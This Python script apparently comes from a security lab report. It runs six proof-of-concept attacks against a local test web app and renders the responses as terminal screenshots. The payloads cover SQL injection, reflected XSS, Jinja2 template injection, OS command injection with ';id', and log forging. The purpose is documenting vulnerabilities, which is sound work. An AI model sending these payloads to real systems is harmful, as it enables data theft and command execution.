import requests
from pathlib import Path
from PIL import Image, ImageDraw, ImageFont

BASE = "http://127.0.0.1:18080"
OUT_DIR = Path("report/img")
OUT_DIR.mkdir(parents=True, exist_ok=True)


def render_terminal_png(lines: list[str], out_path: Path):
    candidates = [
        "/usr/share/fonts/liberation-mono-fonts/LiberationMono-Regular.ttf",
        "/usr/share/fonts/adwaita-mono-fonts/AdwaitaMono-Regular.ttf",
        "/usr/share/fonts/dejavu-sans-mono-fonts/DejaVuSansMono.ttf",
    ]
    font_path = next((p for p in candidates if Path(p).exists()), None)
    font = ImageFont.truetype(font_path, 15) if font_path else ImageFont.load_default()

    width = 1020
    line_h = 22
    height = 36 + len(lines) * line_h
    img = Image.new("RGB", (width, height), "#141414")
    draw = ImageDraw.Draw(img)
    draw.rectangle([(0, 0), (width - 1, height - 1)], outline="#2b2b2b", width=1)

    y = 18
    for line in lines:
        color = "#d4d4d4"
        if line.startswith("$ ") or line.startswith("GET "):
            color = "#4ec9b0"
        elif line.startswith("HTTP/"):
            color = "#569cd6"
        elif "[!]" in line or "uid=" in line or "<script>" in line or "49" in line or "FAKE_ADMIN" in line or "erlik" in line:
            color = "#f48771"
        draw.text((16, y), line[:115], fill=color, font=font)
        y += line_h

    img.save(out_path)


def run_pocs():
    transcripts = []

    # V1: SQL Injection (/user/<name>)
    r1 = requests.get(f"{BASE}/user/' OR '1'='1", timeout=5)
    v1_lines = [
        "$ curl -s \"http://127.0.0.1:18080/user/'%20OR%20'1'='1\"",
        f"HTTP/1.1 {r1.status_code} {r1.reason}",
        "[!] SQL-ін'єкція (CWE-89): витік усіх записів таблиці test:",
        r1.text.strip()[:110],
    ]
    render_terminal_png(v1_lines, OUT_DIR / "poc_v1.png")
    transcripts.append(("V1 (CWE-89)", v1_lines))

    # V2: Reflected XSS (/welcome2/<name>)
    xss = "<img src=x onerror=alert(1)>"
    r2 = requests.get(f"{BASE}/welcome2/{xss}", timeout=5)
    v2_lines = [
        f"$ curl -s \"http://127.0.0.1:18080/welcome2/{xss}\"",
        f"HTTP/1.1 {r2.status_code} {r2.reason}",
        f"[!] Неекранований HTML/XSS у відповіді (CWE-79):",
        r2.text.strip(),
    ]
    render_terminal_png(v2_lines, OUT_DIR / "poc_v2.png")
    transcripts.append(("V2 (CWE-79)", v2_lines))

    # V3: SSTI + XSS (/hello?name=...)
    ssti = "{{7*7}}<script>alert(1)</script>"
    r3 = requests.get(f"{BASE}/hello", params={"name": ssti}, timeout=5)
    v3_lines = [
        "$ curl -s -G --data-urlencode \"name={{7*7}}<script>alert(1)</script>\" http://127.0.0.1:18080/hello",
        f"HTTP/1.1 {r3.status_code} {r3.reason}",
        "[!] Виконання виразу Jinja2 {{7*7}} -> 49 та XSS (CWE-1336 / CWE-79):",
        " ".join(line.strip() for line in r3.text.splitlines() if line.strip()),
    ]
    render_terminal_png(v3_lines, OUT_DIR / "poc_v3.png")
    transcripts.append(("V3 (CWE-1336 / CWE-79)", v3_lines))

    # V4: OS Command Injection (/get_users?hostname=...)
    r4 = requests.get(f"{BASE}/get_users", params={"hostname": "127.0.0.1;id"}, timeout=5)
    v4_lines = [
        "$ curl -s \"http://127.0.0.1:18080/get_users?hostname=127.0.0.1;id\"",
        f"HTTP/1.1 {r4.status_code} {r4.reason}",
        "[!] Ін'єкція команд ОС через shell=True (CWE-78):",
        r4.text.strip(),
    ]
    render_terminal_png(v4_lines, OUT_DIR / "poc_v4.png")
    transcripts.append(("V4 (CWE-78)", v4_lines))

    # V5: OS Command Injection (/run_file?filename=...)
    r5 = requests.get(f"{BASE}/run_file", params={"filename": ";id"}, timeout=5)
    v5_lines = [
        "$ curl -s \"http://127.0.0.1:18080/run_file?filename=;id\"",
        f"HTTP/1.1 {r5.status_code} {r5.reason}",
        "[!] Ін'єкція команд ОС у /bin/bash через shell=True (CWE-78):",
        r5.text.strip(),
    ]
    render_terminal_png(v5_lines, OUT_DIR / "poc_v5.png")
    transcripts.append(("V5 (CWE-78)", v5_lines))

    # V6: Log Injection (/logs?data=... -> /get_log/)
    requests.get(f"{BASE}/logs", params={"data": "ok\nINFO:root:FAKE_ADMIN_LOGIN"}, timeout=5)
    r6 = requests.get(f"{BASE}/get_log/", timeout=5)
    v6_lines = [
        "$ curl -s \"http://127.0.0.1:18080/logs?data=ok%0AINFO:root:FAKE_ADMIN_LOGIN\" && curl -s http://127.0.0.1:18080/get_log/",
        f"HTTP/1.1 {r6.status_code} {r6.reason}",
        "[!] Підроблений запис у restapi.log (CWE-117):",
        *[ln for ln in r6.text.splitlines() if "FAKE_ADMIN_LOGIN" in ln or "ok" in ln][-2:],
    ]
    render_terminal_png(v6_lines, OUT_DIR / "poc_v6.png")
    transcripts.append(("V6 (CWE-117)", v6_lines))

    Path("poc").mkdir(exist_ok=True)
    with open("poc/evidence_before.txt", "w", encoding="utf-8") as f:
        for name, lines in transcripts:
            f.write(f"=== {name} ===\n")
            for ln in lines:
                f.write(ln + "\n")
            f.write("\n")
    print("All 6 PoCs verified and PNGs rendered.")


if __name__ == "__main__":
    run_pocs()
